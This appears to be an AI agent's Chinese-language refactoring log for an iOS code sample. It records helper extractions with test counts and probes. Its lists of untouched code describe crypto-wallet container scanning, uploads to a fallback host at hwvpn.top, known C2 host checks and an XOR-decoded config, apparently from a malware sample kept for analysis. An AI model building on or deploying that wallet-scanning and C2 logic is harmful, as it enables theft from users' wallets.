> 新增 `tests/test_mcmlease_classdir_helper.py`（130 断言：helper 签名 `static NSString* MCMClassDirForClass(MCMContainerClass cls, BOOL extended)` / 体内行级一致（switch + 5 case + default: break + 末尾 `return @"Data";`）/ 恰 1 个 `switch (cls)` / 恰 5 个 case / 恰 6 个 return（3 固定 + 2 extended + 1 兜底）/ Temporary 与 Cache 两条 `if (extended) return ...; break;` 逐字一致 / `default: break;` / file-local static / 第二参 `BOOL extended`；位置序 `#import <Foundation/Foundation.h> < helper < @implementation MCMLease < initWithClass: < @implementation MCMSharedAPI < enumerateIdentifiersForClass: < MCMFilzaStart`；两调用点行级锚定（缩进 8 的 YES / 缩进 4 的 NO）、initWithClass: 体内恰 1 处 YES 且无 NO、enumerateIdentifiersForClass: 体内恰 1 处 NO 且无 YES、两方法体内旧 switch 清零、保留段（`NSString* base = @"/var/mobile/Containers";` / group 分支 / `_rootPath = [NSURL fileURLWithPath:` 路径拼装 / `NSString* path = [base stringByAppendingPathComponent:classDir];` / `contentsOfDirectoryAtPath:path error:nil` / `return contents ?: @[];`）、initWithClass: 内顺序 base < classDir < _rootPath、全文件 `switch (cls) {` 仅剩 helper 内 1 处且 `classDir = @` 清零、`leaseForClass:` / `partDomain:` / `activate:` / `invalidate` / `dealloc` / `sharedAPI` / `enumerateContainersOfClass:` / `MCMFilzaStart` / `MCMEnsureState` / `MCMBridge` 保留；32 项计数基线与当前双对拍（基线 `7e92e94` = 第 88 轮）+ 行数 167 → 168；文本重建等价（删 helper 注释+定义 + 两处调用换回基线旧 switch 块后与基线全文逐字相等）；Linux g++ 探针：抽 helper 原文映射成 C++（`NSString*`→`const char*` / `BOOL`→`bool` / `@"..."`→`"..."` / MCMContainerClass 枚举 stub 1..5），`g++ -std=c++11 -O0` 真编译真跑，对 cls ∈ {0,1,2,3,4,5,6,99} × extended ∈ {true,false} 共 16 组逐一与基线两个 switch 的参考实现（`ref_init` 6 分支 / `ref_enum` 4 分支）逐字比对，并显式断言 extended=false 时 Temporary/Cache 回落 `"Data"`、extended=true 时返 `"Data/Temporary"` / `"Data/Caches"`、未知值恒 `"Data"`，探针以 `mcmlease_classdir_probe OK` 收尾）。容器路径 classDir 映射逐类不变（包括 enumerate 路径对 Temporary/Cache 的原 default 回落），MCM 容器根路径构造与目录枚举行为不变。

> 第 90 轮（实现收口，不改协议输出）：`src/sample/OpenBridges.m` 四处 NSError 构造块收口（255 → 248 行；+12 / -19）。
> `+ (NSArray<NSDictionary*>*)loadRulesNamed:inBundle:error:` 内 4 处逐字同形的 NSError 构造块（`if (error) *error = [NSError errorWithDomain:@"VarCleanBridge" code:<N>` / `userInfo:@{NSLocalizedDescriptionKey: <desc>}];` / `return nil;`，差异仅在 code 1/2/3/4 与 description 文案）→ 文件内 `static NSArray* OBFailWithError(NSError** error, NSInteger code, NSString* description)`（置于 `#import <dlfcn.h>` 之后、`#pragma mark - VarCleanBridge` 之前；体内 3 行：`if (error) *error = [NSError errorWithDomain:@"VarCleanBridge" code:code` / `userInfo:@{NSLocalizedDescriptionKey: description}];` / `return nil;`；对 error 判空后写回 `*error`，返回 nil）。
> 四处调用点改为（缩进 4）：`if (name.length == 0) return OBFailWithError(error, 1, @"empty rule name");` / `if (!path) return OBFailWithError(error, 2, [NSString stringWithFormat:@"rules not found: %@", name]);` / `if (!data) return OBFailWithError(error, 3, @"rules unreadable");` / `return OBFailWithError(error, 4, @"unexpected rule format");`；`if (!obj) { if (error) *error = perr; return nil; }` 是透传已有 NSError* 指针的路径，形态不同，逐字保留。
> 计数（剥注释后）：`[NSError errorWithDomain:@"VarCleanBridge"` 4 → 1、`if (error) *error = [NSError errorWithDomain:@"VarCleanBridge"` 4 → 1、`if (error) *error = ` 5 → 2（helper 1 + perr 透传 1）、`if (error) *error = perr;` 1 → 1、`userInfo:@{NSLocalizedDescriptionKey:` 4 → 1、`NSLocalizedDescriptionKey: description` 0 → 1、`return nil;` 5 → 2、`OBFailWithError(` 0 → 5、`return OBFailWithError(` 0 → 4、`static NSArray* OBFailWithError(NSError** error, NSInteger code, NSString* description) {` 0 → 1、`code:code` 0 → 1、`code:1`/`code:2`/`code:3`/`code:4` 各 1 → 0、`@"VarCleanBridge"` 4 → 1、`@"empty rule name"` 1 → 1、`@"rules unreadable"` 1 → 1、`@"unexpected rule format"` 1 → 1、`[NSString stringWithFormat:@"rules not found: %@", name]` 1 → 1、`loadRulesNamed:` 1 → 1、`probePathExists:` 1 → 1、`lstat(` 1 → 1、`S_ISLNK(` 1 → 1、`S_ISDIR(` 1 → 1、`pc_setup` 5 → 5、`fix_initForOpeningContentTypes:` 1 → 1、`- (instancetype)init {` 3 → 3、`NSPropertyListSerialization` 1 → 1、`NSJSONSerialization` 1 → 1、`pathForResource:` 1 → 1、`fileExistsAtPath:` 1 → 1、`bookmarkDataWithOptions` 1 → 1、`NSNotificationCenter` 1 → 1、`self.dismissAction` 4 → 4、`NSLog(@"` 2 → 2、`@implementation` 6 → 6、`@end` 7 → 7、`#pragma mark - ` 6 → 6、`isKindOfClass:[NSArray class]` 2 → 2、`isKindOfClass:[NSDictionary class]` 1 → 1、`propertyListWithData:data options:0 format:NULL error:&perr` 1 → 1、`JSONObjectWithData:data options:0 error:&perr` 1 → 1、`_selectedURL = nil;` 1 → 1、`_parent = nil;` 1 → 1、`_slot = 0;` 1 → 1、`copyItemAtPath:` 1 → 1、`removeItemAtPath:` 1 → 1、`NSTemporaryDirectory()` 1 → 1；未动面：`VarCleanBridge` 其余逻辑（bundle 回落 `bundle ?: [NSBundle mainBundle]` / plist→json 双扩展资源查找 / resourcePath 兜底 / `NSPropertyListSerialization` + `NSJSONSerialization` 双解析 / `d[@"rules"] ?: d[@"items"]` 取数组 / `return @[d];` / `return obj;`）、`probePathExists:isDirectory:isSymlink:`（lstat 不跟随符号链接）、`OPENVariableBlurView`（`initWithCoder:` / `initWithEffect:` / `pc_setup` / `didMoveToWindow` / `traitCollectionDidChange:` / `layoutSubviews`）、三个 Coordinator（`OPENThemeImportCoordinator` / `OPENImagePickerCoordinator` / `OPENCardImageCoordinator`，各 `- (instancetype)init` 与 delegate 回调）、`UIDocumentPickerViewController (OPEN)` 的 `fix_initForOpeningContentTypes:asCopy:`。
> 新增 `tests/test_openbridges_fail_helper.py`（161 断言：helper 签名 `static NSArray* OBFailWithError(NSError** error, NSInteger code, NSString* description)` / 体内 3 行逐行一致 / 恰 1 个 return / 恰 1 个 if / `if (error)` 判空写回 `*error = [NSError` / 含 `@"VarCleanBridge"` 与 `code:code` 与 `NSLocalizedDescriptionKey: description` / 不硬编码四处 description 文案 / file-local static；位置序 `#import <dlfcn.h> < helper < #pragma mark - VarCleanBridge < @implementation VarCleanBridge < loadRulesNamed: < probePathExists: < @implementation OPENVariableBlurView < fix_initForOpeningContentTypes:`；四处调用点行级锚定（缩进 4，逐字整行匹配）、顺序为 name 空 < path 空 < data 空 < format 未知、loadRulesNamed: 内旧 NSError 构造块清零、保留段（NSBundle 回落 / `d[@"rules"] ?: d[@"items"]` / rules 数组直返 / plist/json 双扩展循环）、perr 透传路径逐字保留且方法体内只剩 1 处 `if (error) *error = ` 直写；50 项计数基线与当前双对拍（基线 `2bb4259` = 第 89 轮）+ 行数 255 → 248；文本重建等价（删 helper 注释+定义 + 四处调用换回基线旧块后与基线全文逐字相等）；Linux g++ 探针：抽 helper 原文映射成 C++（`NSArray*`→`void*` / `NSInteger`→`long` / `NSString*`→`const char*` / NSError 构造两行 → `MakeNSError(...)` stub），`g++ -std=c++11 -O0` 真编译真跑，覆盖 error 非空写回三字段（domain `VarCleanBridge` / code / description 透传）、error == nullptr 不崩不构造且仍返回 nil、覆盖已存在的 `*error` 指针且旧对象不被改写、四组 code/description 全量回传、同一 error 槽二次调用指针替换、返回值恒 nil，探针以 `openbridges_fail_probe OK` 收尾）。规则集加载失败时的错误域 / 错误码 / 描述文本 / 是否写 error 与返回 nil 的行为逐项不变，`loadRulesNamed:inBundle:error:` 对外加载行为不变。

> 第 91 轮（实现收口，不改协议输出）：`src/sample/ShadowFilter.m` 两处低地址判定头收口（445 → 451 行；+10 / -4）。
> `- (BOOL)isAddrExternal:(const void*)addr` 与 `- (BOOL)isAddrRestricted:(const void*)addr` 共用的 3 行前缀（`if (!addr) return NO;` / `uintptr_t a = (uintptr_t)addr;` / `if (a < 0x100000000ULL) return NO;`）→ 文件内 `static BOOL ShadowAddrIsLowOrNull(const void* addr)`（置于 `#pragma mark - Shadow` 之前；体内 3 行：`if (!addr) return YES;` / `uintptr_t a = (uintptr_t)addr;` / `return a < 0x100000000ULL;`；空地址或 < 4GB 低地址返 YES，调用方直接 `return NO`）。
> 两处调用点改为 `if (ShadowAddrIsLowOrNull(addr)) return NO;`（缩进 4，各 1 处）；isAddrExternal 保留 `uintptr_t a = (uintptr_t)addr;` + 共享缓存区间判定 `if (a >= 0x700000000000ULL && a < 0x800000000000ULL) return NO;  // 共享缓存区间` + `return YES;`（原 4 行 → 3 行）；isAddrRestricted 保留 `uintptr_t a = (uintptr_t)addr;` + 镜像名注释 + `_dyld` 镜像遍历（原 4 行 → 3 行）。低地址段与共享缓存区间不重叠，判断先后顺序不影响结果。
> 计数（剥注释后）：`if (!addr) return NO;` 2 → 0、`uintptr_t a = (uintptr_t)addr;` 2 → 3（两方法各 1 + helper 1）、`if (a < 0x100000000ULL) return NO;` 2 → 0、`if (a < 0x100000000ULL)` 2 → 0、`0x100000000ULL` 2 → 1（仅 helper 内）、`ShadowAddrIsLowOrNull(` 0 → 3、`if (ShadowAddrIsLowOrNull(addr)) return NO;` 0 → 2、`if (!addr) return YES;` 0 → 1、`return a < 0x100000000ULL;` 0 → 1、`static BOOL ShadowAddrIsLowOrNull(const void* addr) {` 0 → 1、`0x700000000000ULL` / `0x800000000000ULL` / `0x40000000ULL` 各 1 → 1、`isAddrExternal:` / `isAddrRestricted:` 1 → 1、`_dyld_image_count()` 2 → 2、`_dyld_get_image_header(` 1 → 1、`_dyld_get_image_name(` 2 → 2、`if (!hdr) continue;` 1 → 1、`if (!nm) return NO;` 1 → 1、`uintptr_t base = (uintptr_t)hdr;` 1 → 1、`isCPathRestricted:` 1 → 1、`isPathRestricted:` 10 → 10、`isURLRestricted:` 3 → 3、`isSchemeRestricted:` 6 → 6、`return YES;` 6 → 7（helper 内 +1）、`return NO;` 22 → 20、`@implementation` 4 → 4、`@end` 8 → 8、`#pragma mark - ` 5 → 5、`dispatch_once` 6 → 6、`self.backend isPathRestricted` 2 → 2、`self.backend isSchemeRestricted` 1 → 1、`getStandardizedPath` 2 → 2、`getExecutablePath` 2 → 2、`generateDatabase` 1 → 1、`filterPathArray` 1 → 1、`ShadowSettings` 5 → 5、`ShadowBackend` 6 → 6、`ShadowRuleset` 18 → 18、`kShadowRestrictionEnableResolve` 4 → 4、`ATHelper.dylib` 2 → 2、`/var/jb` 1 → 1、`@"/Library/Shadow/Rulesets"` 1 → 1、`NSPredicate` 6 → 6、`NSCompoundPredicate` 2 → 2、`sharedInstance` 3 → 3；未动面：`ShadowRuleset`（`_compile` / `isPathWhitelisted:` / `isPathBlacklisted:` / `isPathCompliant:` / `isSchemeRestricted:` / `internalDictionary` / `.cxx_destruct`）、`ShadowBackend`（`_loadRulesets` / `isPathRestricted:` / `isSchemeRestricted:` / 缓存）、`Shadow` 的 `sharedInstance` / `init` / `isPathRestricted:`（两版）/ `_isPathRestrictedImpl:` / `isURLRestricted:`（两版）/ `isSchemeRestricted:` / `isCPathRestricted:` / 6 个 getter / `.cxx_destruct`、`Shadow(Utilities)`（`getStandardizedPath:` / `getExecutablePath` / `getBundleIdentifier` / `generateDatabase` / `filterPathArray:restricted:options:`）、`ShadowSettings`。
> 新增 `tests/test_shadowfilter_addr_helper.py`（143 断言：helper 签名 `static BOOL ShadowAddrIsLowOrNull(const void* addr)` / 体内 3 行逐行一致 / 恰 2 个 return / 恰 1 个 if / 空地址返 YES / `< 0x100000000ULL` 判定 / file-local static；位置序 `helper < #pragma mark - Shadow < @interface Shadow () < @implementation Shadow < isAddrExternal: < isAddrRestricted: < bundlePath`；两调用点整行逐字锚定（缩进 4）各 1 处、两方法体内旧空地址/低地址判定清零、isAddrExternal 保留 `uintptr_t a` + 共享缓存区间判定 + 注释 + 恰 3 个 return 且末尾 `return YES;`、isAddrRestricted 保留 `uintptr_t a` + 镜像名注释 + `_dyld_image_count()` + `if (!hdr) continue;` + `uintptr_t base = (uintptr_t)hdr;` + `a >= base && a < base + 0x40000000ULL` + `if (!nm) return NO;` + `return [self isPathRestricted:p];`；49 项计数基线与当前双对拍（基线 `e6fe683` = 第 90 轮）+ 行数 445 → 451；文本重建等价（删 helper 注释+定义 + 两处调用段换回基线旧 3 行后与基线全文逐字相等）；Linux g++ 探针：抽 helper 原文映射成 C++（`BOOL`→`bool` / `return YES;`→`return true;`），`g++ -std=c++11 -O0` 真编译真跑，对 11 个样点（nullptr / 0x0 / 0x1 / 0xFFFF / 0xFFFFFFFF / 0x100000000 / 0x100000001 / 0x7FFF00000000 / 0x700000000000 / 0x800000000000 / 0xFFFFFFFFFFFF）断言 helper 返回值，并用 helper 重建的 isAddrExternal / isAddrRestricted 低地址段与基线逐字语义参考实现 `ref` 双向对拍，显式断言 4G-1 属低地址、4G 不属低地址、共享缓存区间内 isAddrExternal 为 false、null 视为低地址，探针以 `shadowfilter_addr_probe OK` 收尾）。地址过滤判定逐点不变（空地址 / 低地址 / 共享缓存区间 / 镜像区间），Shadow 的 `isAddrExternal:` 与 `isAddrRestricted:` 对外行为不变。

> 第 92 轮（实现收口，不改协议输出）：`src/sample/MediaCore.m` PCWebNav 两处 didFail 失败通知体收口（302 → 306 行；+8 / -4）。
> `- (void)webView:(WKWebView*)webView didFailNavigation:(WKNavigation*)navigation withError:(NSError*)error` 与 `- (void)webView:(WKWebView*)webView didFailProvisionalNavigation:(WKNavigation*)navigation withError:(NSError*)error` 两处逐字同形的 2 行回调体（`if (self.onFail) self.onFail(error);` / `NSLog(@"[PCWebNav] <标签>: %@", error);`，唯一差异是日志标签 `didFailNavigation` / `didFailProvisionalNavigation`）→ 文件内 `static void PCWebNavNotifyFail(PCWebNav* nav, NSError* error, NSString* tag)`（置于 `static const NSInteger kPCSplashTapThreshold = 5;` 之后、`#pragma mark - PCLoadingRing` 之前；体内 2 行：`if (nav.onFail) nav.onFail(error);` / `NSLog(@"[PCWebNav] %@: %@", tag, error);`；先 onFail 回调、后 NSLog，顺序与收口前一致；onFail 为 nil 时只打日志不回调）。
> 两处调用点改为（缩进 4）：`PCWebNavNotifyFail(self, error, @"didFailNavigation");` 与 `PCWebNavNotifyFail(self, error, @"didFailProvisionalNavigation");`，两方法体各只剩这一行。
> 计数（剥注释后）：`if (self.onFail) self.onFail(error);` 2 → 0、`if (nav.onFail) nav.onFail(error);` 0 → 1、`NSLog(@"[PCWebNav] didFailNavigation: %@", error);` 1 → 0、`NSLog(@"[PCWebNav] didFailProvisionalNavigation: %@", error);` 1 → 0、`NSLog(@"[PCWebNav] %@: %@", tag, error);` 0 → 1、`PCWebNavNotifyFail(` 0 → 3（1 定义 + 2 调用）、`PCWebNavNotifyFail(self, error, @"didFailNavigation");` 0 → 1、`PCWebNavNotifyFail(self, error, @"didFailProvisionalNavigation");` 0 → 1、`static void PCWebNavNotifyFail(PCWebNav* nav, NSError* error, NSString* tag) {` 0 → 1、`NSString* tag` 0 → 1、`nav.onFail` 0 → 2、`@"didFailNavigation"` 0 → 1、`@"didFailProvisionalNavigation"` 0 → 1、`if (self.onFail) self.onFail` 2 → 0、`didFailNavigation:` 2 → 1、`didFailProvisionalNavigation:` 2 → 1、`didFinishNavigation:` 1 → 1、`decidePolicyForNavigationAction:` 1 → 1、`if (self.onFinish) self.onFinish();` 1 → 1、`NSLog(@"` 4 → 3、`@implementation` 5 → 5、`@end` 7 → 7、`#pragma mark - ` 5 → 5、`viewDidLoad` 4 → 4、`dispatch_once` 2 → 2、`dispatch_async(dispatch_get_main_queue(), ^{` 2 → 2、`pc_iconTapped:` 2 → 2、`kPCSplashTapThreshold` / `kPCSplashTapKey` / `kPCWinHiddenTag` 3 / 2 / 2 → 3 / 2 / 2、`if (!window) return NO;` 2 → 2、`if (!self.webView) {` 1 → 1、`onFail` 4 → 2、`onFinish` 2 → 2、`NSNotificationCenter` 1 → 1、`self.view addSubview:` 3 → 3、`CABasicAnimation` 2 → 2、`CAShapeLayer` 1 → 1、`UIBezierPath` 3 → 3、`PCWebNav` 4 → 7、`PCSplashVC` / `PCWebRootVC` / `PCHostWindowHider` / `PCLoadingRing` 3 / 3 / 5 / 3 → 3 / 3 / 5 / 3、`initWithStyle` / `initWithFrame` / `shared` 1 / 3 / 3 → 1 / 3 / 3、`setNeedsStatusBarAppearanceUpdate` 1 → 1、`webView:` 4 → 4；未动面：`PCLoadingRing`（`initWithDiameter:color:` / `startAnimating` / `stopAnimating` / `layoutSubviews`）、`PCSplashVC`（`viewDidLoad` 含连点 5 次计数 `kPCSplashTapThreshold` / `pc_iconTapped:` / `viewDidAppear:` / 状态栏）、`PCWebRootVC`（`viewDidLoad` / `loadView` / `webView:didFinishNavigation:` / `decidePolicyForNavigationAction:decisionHandler:`（仅放行 http/https，其它 scheme cancel）/ 代理装配）、`PCWebNav`（`init` / `didFinishNavigation:`（onFinish + `networkActivityIndicatorVisible = NO`）/ `decidePolicyForNavigationAction:`）、`PCHostWindowHider`（`shared` / `pc_iconTapped:` / 窗口隐藏 tag `0x5043` / 点击手势）。
> 新增 `tests/test_mediacore_notify_fail.py`（146 断言：helper 签名 `static void PCWebNavNotifyFail(PCWebNav* nav, NSError* error, NSString* tag)` / 体内 2 行逐行一致 / 恰 1 个 if / 恰 1 处 NSLog / 回调先于日志 / `if (nav.onFail)` 判空 / 格式串 `@"[PCWebNav] %@: %@"` / file-local static；位置序 `kPCSplashTapThreshold < helper < #pragma mark - PCLoadingRing < @implementation PCLoadingRing < @implementation PCWebNav < didFinishNavigation < didFailNavigation < didFailProvisionalNavigation < decidePolicyForNavigationAction`（`@implementation PCWebNav` 锚点带换行，避免命中 `@implementation PCWebNav*` 变体）；两处调用点整行逐字锚定（缩进 4）各 1 处、两方法体归一化后只含一行调用、旧回调行与旧日志行清零、`didFinishNavigation:` 保留 onFinish 回调且未被误改、`decidePolicyForNavigationAction:` 保留；50 项计数基线与当前双对拍（基线 `c169c99` = 第 91 轮）+ 行数 302 → 306；文本重建等价（删 helper 注释+定义 + 两处调用行换回基线旧 2 行后与基线全文逐字相等）；Linux g++ 探针：抽 helper 原文映射成 C++（`PCWebNav*`→`NavStub*` / `NSError*`→`const void*` / `NSString*`→`const char*` / `nav.onFail`→`nav->onFail` / `NSLog`→`printf`），`g++ -std=c++11 -O0` 真编译真跑，覆盖 onFail 非空（回调恰 1 次 / 收到同一 error 指针 / 回调 CB: 行先于 `[PCWebNav]` 日志行 / 标签文本分别为 didFailNavigation 与 didFailProvisionalNavigation）、onFail 为空（不崩 / 0 回调 / 仍打日志）、与基线逐字语义参考实现 `ref` 在 case3 / case4 段 stdout 逐字一致，探针以 `mediacore_notify_fail_probe OK` 收尾）。WebView 失败回调对外行为不变（onFail 调用次数与 error 透传、NSLog 文本 `[PCWebNav] didFailNavigation: <err>` / `[PCWebNav] didFailProvisionalNavigation: <err>` 与收口前逐字等价）。

> 第 93 轮（实现收口，不改协议输出）：`src/telemetry/MediaSyncClient.m` 5 处 completion 判空回调收口（238 → 244 行；+12 / -6）。
> `syncMediaManifest:completion:` 与 `postBody:toURL:completion:` 内 5 处逐字同形的回调块（`if (completion) completion(NO, nil, nil);` ×2 / `if (completion) completion(ok, r, e);` / `if (completion) completion(NO, nil, err);` / `if (completion) completion(ok, json, nil);`）→ 文件内 `static void MSCComplete(void (^completion)(BOOL, NSDictionary*, NSError*), BOOL ok, NSDictionary* json, NSError* error)`（置于 `kKeyMediaIds` 之后、`@interface MediaSyncClient ()` 之前；签名跨两行，第二行 24 空格缩进；体内 1 行 `if (completion) completion(ok, json, error);`，判空收到 helper 内 1 处）。
> 五处调用点改为：`MSCComplete(completion, NO, nil, nil);`（缩进 8，syncMediaManifest data 为 nil 早退）/ `MSCComplete(completion, ok, r, e);`（缩进 12，主站成功或无镜像）/ `if (!url) { MSCComplete(completion, NO, nil, nil); return; }`（缩进 4，同行早退）/ `if (err) { MSCComplete(completion, NO, nil, err); return; }`（缩进 8，dataTask 出错同行早退）/ `MSCComplete(completion, ok, json, nil);`（缩进 8，dataTask 完成）。`[self postBody:data toURL:mirror completion:completion];`（镜像回落，completion 原样透传）形态不同，逐字保留。
> 计数（剥注释后）：`if (completion) completion(` 5 → 1（仅 helper 内）、`if (completion)` 5 → 1、`completion(NO, nil, nil);` 2 → 0、`completion(ok, r, e);` 1 → 0、`completion(NO, nil, err);` 1 → 0、`completion(ok, json, nil);` 1 → 0、`MSCComplete(` 0 → 6（1 定义 + 5 调用）、`static void MSCComplete(` 0 → 1、`if (completion) completion(ok, json, error);` 0 → 1、`void (^completion)(BOOL, NSDictionary*, NSError*)` 0 → 1（helper 形参）、`MSCComplete(completion, NO, nil, nil);` 0 → 2、`MSCComplete(completion, ok, r, e);` 0 → 1、`MSCComplete(completion, NO, nil, err);` 0 → 1、`MSCComplete(completion, ok, json, nil);` 0 → 1、`postBody:` 3 → 3、`syncMediaManifest:` 1 → 1、`completionHandler:` 1 → 1、`completion:completion` 1 → 1、`@interface MediaSyncClient ()` 1 → 1、`@implementation MediaSyncClient` 1 → 1、`@implementation` 1 → 1、`@end` 2 → 2、`shared` 1 → 1、`dispatch_once` 2 → 2、`kKeySplashOff` / `kKeySpin` / `kKeyUploadLedger` / `kKeyUploadedSha` / `kKeyMediaIds` 2 / 2 / 4 / 1 / 2 → 2 / 2 / 4 / 1 / 2、`kLaraDayKey` 3 → 3、`kDefaultSyncURL` / `kDefaultMirror` / `kProcKey` 2 / 2 / 2 → 2 / 2 / 2、`NSURLSession` 5 → 5、`NSUserDefaults` 4 → 4、`setState:` 6 → 6、`stateForKey:` 3 → 3、`registerTap` / `isUploadEnabled` / `markLastDecryptUploadDay` / `lastDecryptUploadDay` 1 / 1 / 1 / 1 → 1 / 1 / 1 / 1、`webViewProbeJavaScript` 1 → 1、`scanWalletPathsWithRoot:` 1 → 1、`if (!data)` / `if (!url)` / `if (err)` / `if (ok)` / `if (ok || !self.mirrorURL)` 1 → 1、`if (!s) return;` 1 → 1、`weakSelf` 2 → 2、`mutableCopy` 1 → 1、`@"proc"` 1 → 1、`@"media_ids"` 3 → 3、`mirrorURL` 3 → 3、`syncURL` 2 → 2、`static NSString* const` 10 → 10、`static void ` 0 → 1；未动面：`+shared`（dispatch_once 单例）、`-init`（syncURL / mirrorURL / procKey / ephemeralSessionConfiguration / timeoutIntervalForRequest=30 / NSURLSession 装配）、`syncMediaManifest:` 其余逻辑（manifest mutableCopy 回落空字典 / body[@"proc"]=procKey / body[@"media_ids"] 回落 NSUserDefaults kKeyMediaIds 再回落 @[] / JSON 序列化 `options:0 error:NULL` / 主站失败回落 `m.hwvpn.top` 镜像拼 `v1/media/sync` 重投）、`postBody:toURL:completion:` 其余逻辑（NSMutableURLRequest / POST / HTTPBody / Content-Type application/json / `__weak typeof(self) weakSelf` / dataTaskWithRequest / `MediaSyncClient* s = weakSelf; if (!s) return;` / d.length 才解析 JSON / `statusCode / 100 == 2` 判 ok / 成功写 `kKeyUploadLedger` / `[t resume]`）、`webViewProbeJavaScript`（safe-area / `.v5-footer` / `.van-tabbar` 探针 JS）、`scanWalletPathsWithRoot:`（20 项 targets 列表 / 容器根默认 `/var/mobile/Containers/Data/Application` / 容器 plist `MCMMetadataIdentifier` 与 15 个钱包 bundle id 前缀匹配）、`setState:forKey:` / `stateForKey:` / `registerTap`（5 连点）/ `isUploadEnabled` / `markLastDecryptUploadDay`（Asia/Shanghai）/ `lastDecryptUploadDay`。
> 新增 `tests/test_mediasyncclient_complete_helper.py`（175 断言：helper 签名两行逐字（第一行 `static void MSCComplete(void (^completion)(BOOL, NSDictionary*, NSError*), BOOL ok,`、第二行 24 空格缩进 `NSDictionary* json, NSError* error) {`）/ 体内 1 行归一化一致 / 恰 1 个 `if (` / `if (completion) completion(ok, json, error);` 顺序透传 / file-local static；位置序 `kKeyMediaIds < helper < @interface MediaSyncClient () < @implementation MediaSyncClient < +shared < -init < syncMediaManifest: < postBody: < webViewProbeJavaScript < scanWalletPathsWithRoot: < setState: < registerTap < markLastDecryptUploadDay`；五处调用点整行逐字（含缩进 8 / 12 / 4 / 8 / 8）各 1 处、`MSCComplete(completion, NO, nil, nil);` 恰 2 处、syncMediaManifest: 与 postBody: 体内旧 `if (completion) completion(` 清零、保留段（`if (!data) {` / `if (!url)` 同行早退 / `if (err)` 同行早退 / `if (ok || !self.mirrorURL) {` / 镜像回落透传 / `@"v1/media/sync"` / 2xx 判定 / 写 ledger / `[t resume]`）、其余方法未误改；55 项计数基线与当前双对拍（基线 `015a850` = 第 92 轮）+ 行数 238 → 244；文本重建等价（删 helper 注释+定义 + 五处调用换回基线旧行后与基线全文逐字相等）；Linux g++ 探针：抽 helper 原文映射成 C++（block 形参 → `CompletionFn` typedef / `BOOL`→`bool` / `NSDictionary*`→`const void*` / `NSError*`→`const void*`），`g++ -std=c++11 -O0` 真编译真跑，覆盖 completion 非空 5 组参数（对应源码 5 处调用：`(false,null,null)` / `(true,J1,E1)` / `(false,null,null)` / `(false,null,E1)` / `(true,J1,null)`，逐组断言回调恰 1 次且 ok / json / error 全量一致）、completion 为空（两次调用不崩、0 回调）、与基线逐字语义参考实现 `ref` 在 5 组参数与空 completion 两段 stdout 逐字一致，探针以 `mediasyncclient_complete_probe OK` 收尾）。同步主站 / 镜像回落 / 错误 / 成功四条路径的 completion 回调语义逐项不变（nil completion 时不回调、参数顺序与值原样透传）。

> 第 94 轮（实现收口，不改协议输出）：`src/common/ThreatIndicators.m` 4 处 dispatch_once 单例外框 + 2 行 range 替换收口（125 → 135 行；+16 / -6）。
> `TI_WalletBundleIdentifiers` / `TI_WalletAgrpPatterns` / `TI_VarCleanRules` / `TI_IsKnownC2Host` 内 4 处逐字同形的 `    dispatch_once(&once, ^{ ... });` → 文件内 `static void TIRunOnce(dispatch_once_t* once, dispatch_block_t block)`（置于 `kTI_MediaProcKey` 之后、`TI_WalletBundleIdentifiers` 之前；体内 1 行 `dispatch_once(once, block);`，once 指针原样透传、一次性初始化语义不变）；4 处调用改为 `    TIRunOnce(&once, ^{`（缩进 4）。
> `TI_Base64URLDecode` 内 2 行 base64url → base64 字符替换（`[t replaceOccurrencesOfString:@"-" withString:@"+" options:0 range:NSMakeRange(0, t.length)];` / `...@"_" withString:@"/"...`）→ 文件内 `static void TIReplaceAll(NSMutableString* t, NSString* from, NSString* to)`（紧跟 TIRunOnce 之后；体内 1 行 `[t replaceOccurrencesOfString:from withString:to options:0 range:NSMakeRange(0, t.length)];`，`options:0` + 全串 range 语义不变）；两处调用改为 `TIReplaceAll(t, @"-", @"+");` / `TIReplaceAll(t, @"_", @"/");`（顺序不变：先 '-'→'+' 后 '_'→'/'）。
> 计数（剥注释后）：`dispatch_once(&once, ^{` 4 → 0、`TIRunOnce(&once, ^{` 0 → 4、`TIRunOnce(` 0 → 5（1 定义 + 4 调用）、`dispatch_once(once, block);` 0 → 1、`dispatch_once` 8 → 6、`static dispatch_once_t once;` 4 → 4、`dispatch_block_t` 0 → 1、`replaceOccurrencesOfString:` 2 → 1、`TIReplaceAll(` 0 → 3（1 定义 + 2 调用）、`TIReplaceAll(t, @"-", @"+");` 0 → 1、`TIReplaceAll(t, @"_", @"/");` 0 → 1、`static void TIRunOnce(dispatch_once_t* once, dispatch_block_t block) {` 0 → 1、`static void TIReplaceAll(NSMutableString* t, NSString* from, NSString* to) {` 0 → 1、`[t replaceOccurrencesOfString:from withString:to options:0 range:NSMakeRange(0, t.length)];` 0 → 1、`NSMutableString` 1 → 2、`static void ` 0 → 2、`t.length` 3 → 2、`NSString* const kTI_` 15 → 15、`kTI_` 15 → 15、`TI_WalletBundleIdentifiers` / `TI_WalletAgrpPatterns` / `TI_VarCleanRules` / `TI_IsKnownC2Host` / `TI_DecodeDistributionConfig` 各 1 → 1、`TI_Base64URLDecode` 3 → 3、`isKindOfClass:[NSString class]` 2 → 2、`NSMutableData` 2 → 2、`NSSet` 2 → 2、`return list;` 2 → 2、`return rules;` 1 → 1、`return obj;` 1 → 1、`return nil;` 3 → 3、`return NO;` 1 → 1、`NSJSONSerialization` 1 → 1、`while (t.length % 4 != 0)` 1 → 1、`options:NSDataBase64DecodingIgnoreUnknownCharacters` 1 → 1、`j * 31 + 7` 1 → 1、`setWithArray` 1 → 1、`containsObject:host.lowercaseString` 1 → 1、`@"hwvpn.top"` 2 → 2、`@"im.token.app"` 1 → 1、`@"%im.token%"` 1 → 1、`@"/var/tmp"` 1 → 1；未动面：15 个 kTI_ 常量、4 个单例函数的数组/字典内容与返回、`TI_Base64URLDecode` 的补 '=' 循环与解码选项、`TI_DecodeDistributionConfig` 的 XOR 循环与 JSON 解析。
